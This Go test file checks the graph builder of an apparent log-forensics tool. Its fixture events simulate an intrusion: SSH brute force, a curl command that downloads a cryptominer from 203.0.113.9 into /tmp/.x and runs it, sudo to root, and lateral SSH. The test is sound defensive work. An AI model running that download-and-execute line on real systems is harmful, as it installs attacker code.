package graph

import (
	"fmt"
	"math/rand"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

var t0 = time.Date(2026, 3, 1, 2, 0, 0, 0, time.UTC)

var hosts = map[string][]string{"web1": {"10.0.0.11"}, "db1": {"10.0.0.12"}}

type kv = map[string]string

func ev(id string, at time.Duration, kind event.Kind, e event.Event) event.Event {
	e.ID, e.Time, e.Kind = id, t0.Add(at), kind
	if e.Host == "" {
		e.Host = "web1"
	}
	return e
}

// intrusion is one attack across two hosts, as the parsers would give it.
func intrusion() []event.Event {
	return []event.Event{
		ev("fail1", 0, event.AuthFail, event.Event{User: "admin", SrcIP: "192.0.2.10"}),
		ev("fail2", time.Second, event.AuthFail, event.Event{User: "admin", SrcIP: "192.0.2.10"}),
		// One login, seen by the auth log and the audit log.
		ev("ok-auth", 10*time.Second, event.AuthOK, event.Event{User: "deploy", SrcIP: "192.0.2.10", PID: 1240, Attrs: kv{"service": "sshd"}}),
		ev("open-auth", 10*time.Second, event.SessionOpen, event.Event{User: "deploy", UID: "1001", PID: 1240, Attrs: kv{"service": "sshd"}}),
		ev("ok-audit", 11*time.Second, event.AuthOK, event.Event{User: "deploy", SrcIP: "192.0.2.10", PID: 1240, Attrs: kv{"service": "sshd"}}),
		ev("open-audit", 12*time.Second, event.SessionOpen, event.Event{User: "deploy", SrcIP: "192.0.2.10", PID: 1240, AUID: "1001", Attrs: kv{"ses": "7"}}),
		ev("bash", 20*time.Second, event.Exec, event.Event{PID: 1300, PPID: 1240, UID: "1001", AUID: "1001", Exe: "/bin/bash", Cmd: "-bash", Attrs: kv{"ses": "7", "euid": "1001"}}),
		ev("curl", 30*time.Second, event.Exec, event.Event{PID: 1301, PPID: 1300, UID: "1001", AUID: "1001", Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/.x/miner http://203.0.113.9/a", Attrs: kv{"ses": "7", "euid": "1001"}}),
		ev("create", 31*time.Second, event.FileCreate, event.Event{PID: 1301, Path: "/tmp/.x/miner", AUID: "1001", Attrs: kv{"ses": "7"}}),
		ev("miner", 32*time.Second, event.Exec, event.Event{PID: 1301, PPID: 1300, UID: "1001", AUID: "1001", Exe: "/tmp/.x/miner", Cmd: "/tmp/.x/miner", Attrs: kv{"ses": "7", "euid": "1001"}}),
		ev("connect", 33*time.Second, event.NetConn, event.Event{PID: 1301, DstIP: "203.0.113.9", DstPort: 443}),
		ev("dns", 29*time.Second, event.DNSQuery, event.Event{Domain: "pool.example.net", Answers: []string{"203.0.113.9", "alias.example.net"}, SrcIP: "10.0.0.11"}),
		ev("sudo", 40*time.Second, event.Sudo, event.Event{AUID: "1001", UID: "1001", Cmd: "id", Attrs: kv{"service": "sudo"}}),
		ev("rootsh", 41*time.Second, event.Exec, event.Event{PID: 1400, PPID: 1300, UID: "0", AUID: "1001", Exe: "/bin/sh", Cmd: "sh", Attrs: kv{"ses": "7", "euid": "0"}}),
		ev("ssh-conn", 60*time.Second, event.NetConn, event.Event{SrcIP: "10.0.0.11", DstIP: "10.0.0.12", DstPort: 22, Attrs: kv{"direction": "out", "peer_host": "db1"}}),
		ev("db-login", 61*time.Second, event.AuthOK, event.Event{Host: "db1", User: "deploy", SrcIP: "10.0.0.11", PID: 77, Attrs: kv{"service": "sshd"}}),
		// The same pid, hours later, is not the same process.
		ev("reuse", 2*time.Hour, event.Exec, event.Event{PID: 1301, PPID: 1, UID: "1001", AUID: "1001", Exe: "/usr/bin/vim", Cmd: "vim", Attrs: kv{"euid": "1001"}}),
	}
}

func edgeOf(t *testing.T, g *Graph, from, to string, rel Rel) *Edge {
	t.Helper()
	for _, e := range g.Out(from, rel) {
		if e.To == to {
			return e
		}
	}
	t.Fatalf("no %s edge from %s to %s; %s has %v", rel, from, to, from, edgesText(g.Out(from)))
	return nil
}

func hasEdge(g *Graph, from, to string, rel Rel) bool {
	for _, e := range g.Out(from, rel) {
		if e.To == to {
			return true
		}
	}
	return false
}

func edgesText(es []*Edge) string {
	var out []string
	for _, e := range es {
		out = append(out, fmt.Sprintf("%s->%s(%s)", e.From, e.To, e.Rel))
	}
	return strings.Join(out, " ")
}

func TestOneLoginSeenInTwoLogsIsOneSession(t *testing.T) {
	g := Build(intrusion(), hosts)
	var sessions []string
	for _, n := range g.Nodes() {
		if n.Kind == Session && n.Host == "web1" {
			sessions = append(sessions, n.ID)
		}
	}
	if !slices.Equal(sessions, []string{"session:web1:7"}) {
		t.Fatalf("sessions on web1: %v", sessions)
	}
	login := edgeOf(t, g, IPID("192.0.2.10"), "session:web1:7", Login)
	for _, id := range []string{"ok-auth", "ok-audit", "open-audit"} {
		if !slices.Contains(login.Events, id) {
			t.Errorf("the login edge lacks %s: %v", id, login.Events)
		}
	}
	as := edgeOf(t, g, "session:web1:7", UserID("web1", "deploy"), As)
	if !slices.Contains(as.Events, "open-auth") {
		t.Errorf("the session opened in the auth log joins the same session: %v", as.Events)
	}
	if n, _ := g.Node("session:web1:7"); n.Attrs["src"] != "192.0.2.10" || n.Attrs["user"] != "deploy" {
		t.Fatalf("%+v", n)
	}
}

func TestFailedLoginsAreCountedPerAddressAndUser(t *testing.T) {
	g := Build(intrusion(), hosts)
	e := edgeOf(t, g, IPID("192.0.2.10"), UserID("web1", "admin"), FailedLogin)
	if e.Count != 2 || !slices.Equal(e.Events, []string{"fail1", "fail2"}) {
		t.Fatalf("%+v", e)
	}
}

func TestProcessesAreTiedToSessionsParentsAndUsers(t *testing.T) {
	g := Build(intrusion(), hosts)
	bash := "process:web1:1300:" + fmt.Sprint(t0.Add(20*time.Second).UnixMilli())
	curl := "process:web1:1301:" + fmt.Sprint(t0.Add(30*time.Second).UnixMilli())
	miner := "process:web1:1301:" + fmt.Sprint(t0.Add(32*time.Second).UnixMilli())
	rootsh := "process:web1:1400:" + fmt.Sprint(t0.Add(41*time.Second).UnixMilli())
	reuse := "process:web1:1301:" + fmt.Sprint(t0.Add(2*time.Hour).UnixMilli())
	edgeOf(t, g, "session:web1:7", bash, Ran)
	edgeOf(t, g, "session:web1:7", rootsh, Ran)
	edgeOf(t, g, bash, curl, Spawned)
	edgeOf(t, g, bash, rootsh, Spawned)
	edgeOf(t, g, curl, miner, Became)
	if hasEdge(g, miner, reuse, Became) || hasEdge(g, curl, reuse, Became) {
		t.Fatal("a pid reused hours later is not the same process becoming another program")
	}
	edgeOf(t, g, bash, UserID("web1", "deploy"), As)
	edgeOf(t, g, rootsh, UserID("web1", "root"), As)
	if n, _ := g.Node(rootsh); n.Attrs["login"] != "deploy" || n.Attrs["user"] != "root" {
		t.Fatalf("root's shell kept the login that started it: %+v", n)
	}
	if n, _ := g.Node(curl); n.Label != "curl (1301)" || n.Attrs["cmd"] == "" {
		t.Fatalf("%+v", n)
	}
}

func TestFileAndNetworkEdgesGoThroughTheRightProcess(t *testing.T) {
	g := Build(intrusion(), hosts)
	curl := "process:web1:1301:" + fmt.Sprint(t0.Add(30*time.Second).UnixMilli())
	miner := "process:web1:1301:" + fmt.Sprint(t0.Add(32*time.Second).UnixMilli())
	edgeOf(t, g, curl, FileID("web1", "/tmp/.x/miner"), Created)
	edgeOf(t, g, miner, IPID("203.0.113.9"), Connected)
	edgeOf(t, g, HostID("web1"), DomainID("pool.example.net"), Queried)
	edgeOf(t, g, DomainID("pool.example.net"), IPID("203.0.113.9"), Resolves)
	if len(g.Out(DomainID("pool.example.net"), Resolves)) != 1 {
		t.Fatal("an answer that is not an address is not an edge")
	}
}

func TestSudoIsAHopBetweenUsers(t *testing.T) {
	g := Build(intrusion(), hosts)
	e := edgeOf(t, g, UserID("web1", "deploy"), UserID("web1", "root"), Became)
	if !slices.Equal(e.Events, []string{"sudo"}) {
		t.Fatalf("%+v", e)
	}
}

func TestLateralMovementNeedsALoginFromAKnownHost(t *testing.T) {
	g := Build(intrusion(), hosts)
	e := edgeOf(t, g, HostID("web1"), HostID("db1"), SSH)
	if !slices.Contains(e.Events, "db-login") || !slices.Contains(e.Events, "ssh-conn") {
		t.Fatalf("the login and the connection that carried it: %+v", e.Events)
	}
	// A login from an address no host owns is not lateral.
	if len(g.In(HostID("web1"), SSH)) != 0 || hasEdge(g, HostID("web1"), HostID("web1"), SSH) {
		t.Fatal("web1 was logged in to from outside")
	}
	// A connection to port 22 with no login behind it adds nothing.
	only := []event.Event{ev("c", 0, event.NetConn, event.Event{SrcIP: "10.0.0.11", DstIP: "10.0.0.12", DstPort: 22, Attrs: kv{"direction": "out"}})}
	if len(Build(only, hosts).In(HostID("db1"), SSH)) != 0 {
		t.Fatal("a connection alone is not a login")
	}
	// A connection long before the login is not its carrier.
	early := []event.Event{
		ev("c", 0, event.NetConn, event.Event{SrcIP: "10.0.0.11", DstIP: "10.0.0.12", DstPort: 22, Attrs: kv{"direction": "out"}}),
		ev("l", time.Hour, event.AuthOK, event.Event{Host: "db1", User: "x", SrcIP: "10.0.0.11"}),
	}
	if e := edgeOf(t, Build(early, hosts), HostID("web1"), HostID("db1"), SSH); slices.Contains(e.Events, "c") {
		t.Fatal("a connection an hour before the login was taken as its carrier")
	}
}

func TestEventsKnowTheirNodes(t *testing.T) {
	g := Build(intrusion(), hosts)
	for id, want := range map[string][]string{
		"fail1":  {HostID("web1"), UserID("web1", "admin"), IPID("192.0.2.10")},
		"create": {FileID("web1", "/tmp/.x/miner"), HostID("web1")},
		"dns":    {DomainID("pool.example.net"), IPID("203.0.113.9")},
		"sudo":   {UserID("web1", "deploy"), UserID("web1", "root")},
	} {
		got := g.NodesOf(id)
		for _, w := range want {
			if !slices.Contains(got, w) {
				t.Errorf("event %s is not linked to %s: %v", id, w, got)
			}
		}
	}
	if len(g.NodesOf("no-such-event")) != 0 {
		t.Fatal("an unknown event has no nodes")
	}
}

func TestNamesResolveNumbersFromOtherLogs(t *testing.T) {
	g := Build(intrusion(), hosts)
	for in, want := range map[string]string{"1001": "deploy", "0": "root", "deploy": "deploy", "4242": "uid:4242", "": ""} {
		if got := g.Names.Name("web1", in); got != want {
			t.Errorf("Name(%q) = %q, want %q", in, got, want)
		}
	}
	// A number is only learnt from events that pair it with a name.
	if got := g.Names.Name("db1", "1001"); got != "deploy" {
		t.Errorf("a name learnt on one host is a guess on another: %q", got)
	}
	n := NewNames([]event.Event{
		{Host: "a", Kind: event.SessionOpen, User: "alice", UID: "1000"},
		{Host: "b", Kind: event.SessionOpen, User: "bob", UID: "1000"},
	})
	if n.Name("a", "1000") != "alice" || n.Name("b", "1000") != "bob" {
		t.Fatal("the same number on two hosts is two users")
	}
	// An event of another kind says nothing about whose number it is.
	n = NewNames([]event.Event{{Host: "a", Kind: event.AuthFail, User: "alice", UID: "1000"}})
	if n.Name("a", "1000") != "uid:1000" {
		t.Fatal("a name was learnt from an event that does not pair them")
	}
}

func TestBuildIsTheSameInAnyOrder(t *testing.T) {
	want := dump(Build(intrusion(), hosts))
	for seed := int64(1); seed <= 20; seed++ {
		evs := intrusion()
		rand.New(rand.NewSource(seed)).Shuffle(len(evs), func(i, j int) { evs[i], evs[j] = evs[j], evs[i] })
		if got := dump(Build(evs, hosts)); got != want {
			t.Fatalf("seed %d gave another graph:\n%s\nwant\n%s", seed, got, want)
		}
	}
}

func dump(g *Graph) string {
	var b strings.Builder
	for _, n := range g.Nodes() {
		fmt.Fprintf(&b, "N %s %s %s %v\n", n.ID, n.Label, n.Kind, n.First.Unix())
	}
	for _, e := range g.Edges() {
		fmt.Fprintf(&b, "E %s -%s-> %s x%d %v\n", e.From, e.Rel, e.To, e.Count, e.Events)
	}
	return b.String()
}

func TestAnEdgeKeepsFewEventsButCountsAll(t *testing.T) {
	var evs []event.Event
	for i := 0; i < 3*MaxEdgeEvents; i++ {
		evs = append(evs, ev(fmt.Sprintf("r%03d", i), time.Duration(i)*time.Second, event.FileRead, event.Event{Path: "/etc/passwd"}))
	}
	g := Build(evs, nil)
	e := edgeOf(t, g, HostID("web1"), FileID("web1", "/etc/passwd"), Read)
	if e.Count != 3*MaxEdgeEvents || len(e.Events) != MaxEdgeEvents || e.Events[0] != "r000" {
		t.Fatalf("count %d, events %d", e.Count, len(e.Events))
	}
	if !e.Last.Equal(t0.Add(time.Duration(3*MaxEdgeEvents-1) * time.Second)) {
		t.Fatalf("last %v", e.Last)
	}
}

func TestProcessesNeverSeenToStartAreKeptApart(t *testing.T) {
	evs := []event.Event{
		ev("a", 0, event.FileWrite, event.Event{PID: 777, Path: "/x", Exe: "/usr/sbin/cron"}),
		ev("b", 48*time.Hour, event.FileWrite, event.Event{PID: 777, Path: "/y"}),
	}
	g := Build(evs, nil)
	var procs []string
	for _, n := range g.Nodes() {
		if n.Kind == Process {
			procs = append(procs, n.ID)
		}
	}
	if len(procs) != 2 || !strings.Contains(procs[0], ":?20260301") || !strings.Contains(procs[1], ":?20260303") {
		t.Fatalf("a pid seen two days apart with no exec is two processes: %v", procs)
	}
}

func TestAnAmbiguousSudoLineMakesNoHop(t *testing.T) {
	evs := []event.Event{ev("s", 0, event.Sudo, event.Event{AUID: "alice", Attrs: kv{"ambiguous": "yes"}})}
	g := Build(evs, nil)
	if len(g.Edges()) != 0 || len(g.NodesOf("s")) == 0 {
		t.Fatalf("edges %v, nodes %v", edgesText(g.Edges()), g.NodesOf("s"))
	}
}

func TestRenamesAndUnresolvedPaths(t *testing.T) {
	evs := []event.Event{
		ev("r", 0, event.FileRename, event.Event{PID: 5, Path: "/srv/a.docx", NewPath: "/srv/a.docx.locked"}),
		ev("u", time.Second, event.FileRead, event.Event{Path: "shadow", Attrs: kv{"path_unresolved": "yes"}}),
	}
	g := Build(evs, nil)
	edgeOf(t, g, FileID("web1", "/srv/a.docx"), FileID("web1", "/srv/a.docx.locked"), RenamedTo)
	if n, _ := g.Node(FileID("web1", "shadow")); n == nil || n.Attrs["unresolved"] != "yes" {
		t.Fatalf("%+v", n)
	}
}

func TestInventoryAddressesAreOwnedByTheirHost(t *testing.T) {
	g := Build(nil, map[string][]string{"web1": {"10.0.0.11", "::ffff:10.0.0.13", "not-an-ip"}})
	edgeOf(t, g, HostID("web1"), IPID("10.0.0.11"), Owns)
	edgeOf(t, g, HostID("web1"), IPID("10.0.0.13"), Owns)
	if g.HostOf("::ffff:10.0.0.13") != "web1" || g.HostOf("10.0.0.99") != "" || g.HostOf("x") != "" {
		t.Fatal("HostOf")
	}
}

func sessionsOn(g *Graph, host string) []string {
	var out []string
	for _, n := range g.Nodes() {
		if n.Kind == Session && n.Host == host {
			out = append(out, n.ID)
		}
	}
	return out
}

func TestTwoRecordsOfOneLoginWithNoSessionNumberAreOneSession(t *testing.T) {
	login := func(id string, at time.Duration, user string) event.Event {
		return ev(id, at, event.AuthOK, event.Event{User: user, SrcIP: "192.0.2.1", PID: 5})
	}
	g := Build([]event.Event{
		login("a1", 0, "alice"), login("a2", 2*time.Second, "alice"), // the auth log and the audit log
		login("b1", 3*time.Second, "bob"),    // another user on a reused pid at nearly the same time
		login("a3", 10*time.Minute, "alice"), // the pid, much later
	}, hosts)
	if s := sessionsOn(g, "web1"); len(s) != 3 {
		t.Fatalf("want three sessions (alice, bob, alice again): %v", s)
	}
	first := g.NodesOf("a1")
	second := g.NodesOf("a2")
	if first[len(first)-1] != second[len(second)-1] {
		t.Fatalf("a1 and a2 are one login: %v %v", first, second)
	}
	if third := g.NodesOf("a3"); third[len(third)-1] == first[len(first)-1] {
		t.Fatal("a login ten minutes later is a new session")
	}
}

func TestALoginFromAnotherHostIsNotCarriedByTheWrongConnection(t *testing.T) {
	h := map[string][]string{"web1": {"10.0.0.11"}, "db1": {"10.0.0.12"}, "app1": {"10.0.0.13"}}
	evs := []event.Event{
		ev("conn-web", 0, event.NetConn, event.Event{SrcIP: "10.0.0.11", DstIP: "10.0.0.12", DstPort: 22, Attrs: kv{"direction": "out"}}),
		ev("login-app", time.Second, event.AuthOK, event.Event{Host: "db1", User: "x", SrcIP: "10.0.0.13"}),
	}
	e := edgeOf(t, Build(evs, h), HostID("app1"), HostID("db1"), SSH)
	if slices.Contains(e.Events, "conn-web") {
		t.Fatalf("web1's connection was credited to app1's login: %v", e.Events)
	}
}

func TestInboundConnectionsPointAtTheHostTheyReached(t *testing.T) {
	evs := []event.Event{ev("in", 0, event.NetConn, event.Event{SrcIP: "192.0.2.10", DstIP: "10.0.0.11", DstPort: 22, Attrs: kv{"direction": "in"}})}
	g := Build(evs, hosts)
	edgeOf(t, g, IPID("192.0.2.10"), HostID("web1"), Connected)
	if hasEdge(g, HostID("web1"), IPID("10.0.0.11"), Connected) {
		t.Fatal("an inbound connection is not one the host made")
	}
}

func TestNameLearningTakesTheFirstNameAndNeverANumber(t *testing.T) {
	n := NewNames([]event.Event{
		{Host: "a", Kind: event.SessionOpen, User: "alice", UID: "1000"},
		{Host: "a", Kind: event.SessionOpen, User: "mallory", UID: "1000"},
		{Host: "a", Kind: event.SessionOpen, User: "2000", UID: "2000"},
		{Host: "a", Kind: event.SessionClose, User: "carol", UID: "3000"},
		{Host: "a", Kind: event.Exec, Attrs: kv{"by": "dave", "by_uid": "4000"}},
	})
	for uid, want := range map[string]string{"1000": "alice", "2000": "uid:2000", "3000": "carol", "4000": "dave"} {
		if got := n.Name("a", uid); got != want {
			t.Errorf("%s: %q, want %q", uid, got, want)
		}
	}
}

func TestASessionOpenRecordedJustBeforeItsLoginStillJoinsIt(t *testing.T) {
	evs := []event.Event{
		ev("open", 0, event.SessionOpen, event.Event{User: "alice", UID: "1000", PID: 9, Attrs: kv{"service": "sshd"}}),
		ev("ok", 3*time.Second, event.AuthOK, event.Event{User: "alice", SrcIP: "192.0.2.1", PID: 9}),
		ev("audit-open", 4*time.Second, event.SessionOpen, event.Event{User: "alice", SrcIP: "192.0.2.1", PID: 9, Attrs: kv{"ses": "3"}}),
	}
	g := Build(evs, hosts)
	if s := sessionsOn(g, "web1"); !slices.Equal(s, []string{"session:web1:3"}) {
		t.Fatalf("%v", s)
	}
	if as := edgeOf(t, g, "session:web1:3", UserID("web1", "alice"), As); !slices.Contains(as.Events, "open") {
		t.Fatalf("%v", as.Events)
	}
	// And the audit record may come first.
	evs[2].Time = t0.Add(-2 * time.Second)
	g = Build(evs, hosts)
	if s := sessionsOn(g, "web1"); !slices.Equal(s, []string{"session:web1:3"}) {
		t.Fatalf("with the audit record first: %v", s)
	}
}

func TestARecordTooFarFromTheLoginDoesNotJoinIt(t *testing.T) {
	evs := []event.Event{
		ev("ok", 0, event.AuthOK, event.Event{User: "alice", SrcIP: "192.0.2.1", PID: 9}),
		ev("audit-open", -10*time.Minute, event.SessionOpen, event.Event{User: "alice", SrcIP: "192.0.2.1", PID: 9, Attrs: kv{"ses": "3"}}),
	}
	if s := sessionsOn(Build(evs, hosts), "web1"); len(s) != 2 {
		t.Fatalf("a record ten minutes before the login is another session: %v", s)
	}
	evs[1].Time = t0.Add(10 * time.Minute)
	if s := sessionsOn(Build(evs, hosts), "web1"); len(s) != 2 {
		t.Fatalf("and so is one ten minutes after: %v", s)
	}
}

func TestNamesWithSeparatorsCannotShareAnID(t *testing.T) {
	ids := map[string]string{}
	add := func(desc, id string) {
		t.Helper()
		if other, dup := ids[id]; dup {
			t.Fatalf("%s and %s have the same ID %q", desc, other, id)
		}
		ids[id] = desc
	}
	add("user alice on web1@db1", UserID("web1@db1", "alice"))
	add("user alice@web1 on db1", UserID("db1", "alice@web1"))
	add("user a@b on c", UserID("c", "a@b"))
	add("user a on b@c", UserID("b@c", "a"))
	add("user a:b on h", UserID("h", "a:b"))
	add("user a%3Ab on h", UserID("h", "a%3Ab"))
	add("user 100% on h", UserID("h", "100%"))
	add("user 100%25 on h", UserID("h", "100%25"))
	add("file b:/x on host a", FileID("a", "b:/x"))
	add("file /x on host a:b", FileID("a:b", "/x"))
	add("file /x on host a", FileID("a", "/x"))
	// And through a whole build: a forged host name cannot become another host's file.
	evs := []event.Event{
		ev("1", 0, event.FileWrite, event.Event{Host: "a", Path: "b:/x"}),
		ev("2", time.Second, event.FileWrite, event.Event{Host: "a:b", Path: "/x"}),
	}
	g := Build(evs, nil)
	var files int
	for _, n := range g.Nodes() {
		if n.Kind == File {
			files++
		}
	}
	if files != 2 {
		t.Fatalf("%d file nodes", files)
	}
}

func TestTheGraphIsBounded(t *testing.T) {
	oldN, oldE := maxNodes, maxEdges
	defer func() { maxNodes, maxEdges = oldN, oldE }()
	for name, lim := range map[string][2]int{"few nodes": {5, 1000}, "few edges": {1000, 5}} {
		t.Run(name, func(t *testing.T) { bounded(t, lim[0], lim[1]) })
	}
}

func bounded(t *testing.T, nodes, edges int) {
	maxNodes, maxEdges = nodes, edges
	var evs []event.Event
	for i := 0; i < 200; i++ {
		evs = append(evs, ev(fmt.Sprintf("e%03d", i), time.Duration(i)*time.Second, event.FileWrite, event.Event{PID: 5, Path: fmt.Sprintf("/f/%d", i)}))
	}
	g := Build(evs, nil)
	if len(g.Nodes()) > nodes || len(g.Edges()) > edges || g.Dropped == 0 {
		t.Fatalf("%d nodes, %d edges, %d dropped", len(g.Nodes()), len(g.Edges()), g.Dropped)
	}
	for _, e := range g.Edges() {
		if _, ok := g.Node(e.From); !ok {
			t.Fatalf("an edge starts at a node that is not there: %+v", e)
		}
		if _, ok := g.Node(e.To); !ok {
			t.Fatalf("an edge ends at a node that is not there: %+v", e)
		}
	}
	for _, id := range g.NodesOf("e199") {
		if _, ok := g.Node(id); !ok {
			t.Fatalf("an event points at a node that is not there: %s", id)
		}
	}
}

func TestHostNamesAreEscapedInProcessIDs(t *testing.T) {
	g := Build([]event.Event{ev("x", 0, event.Exec, event.Event{Host: "a:b", PID: 3, Exe: "/bin/sh"})}, nil)
	for _, n := range g.Nodes() {
		if n.Kind == Process && !strings.HasPrefix(n.ID, "process:a%3Ab:3:") {
			t.Fatalf("%s", n.ID)
		}
	}
}
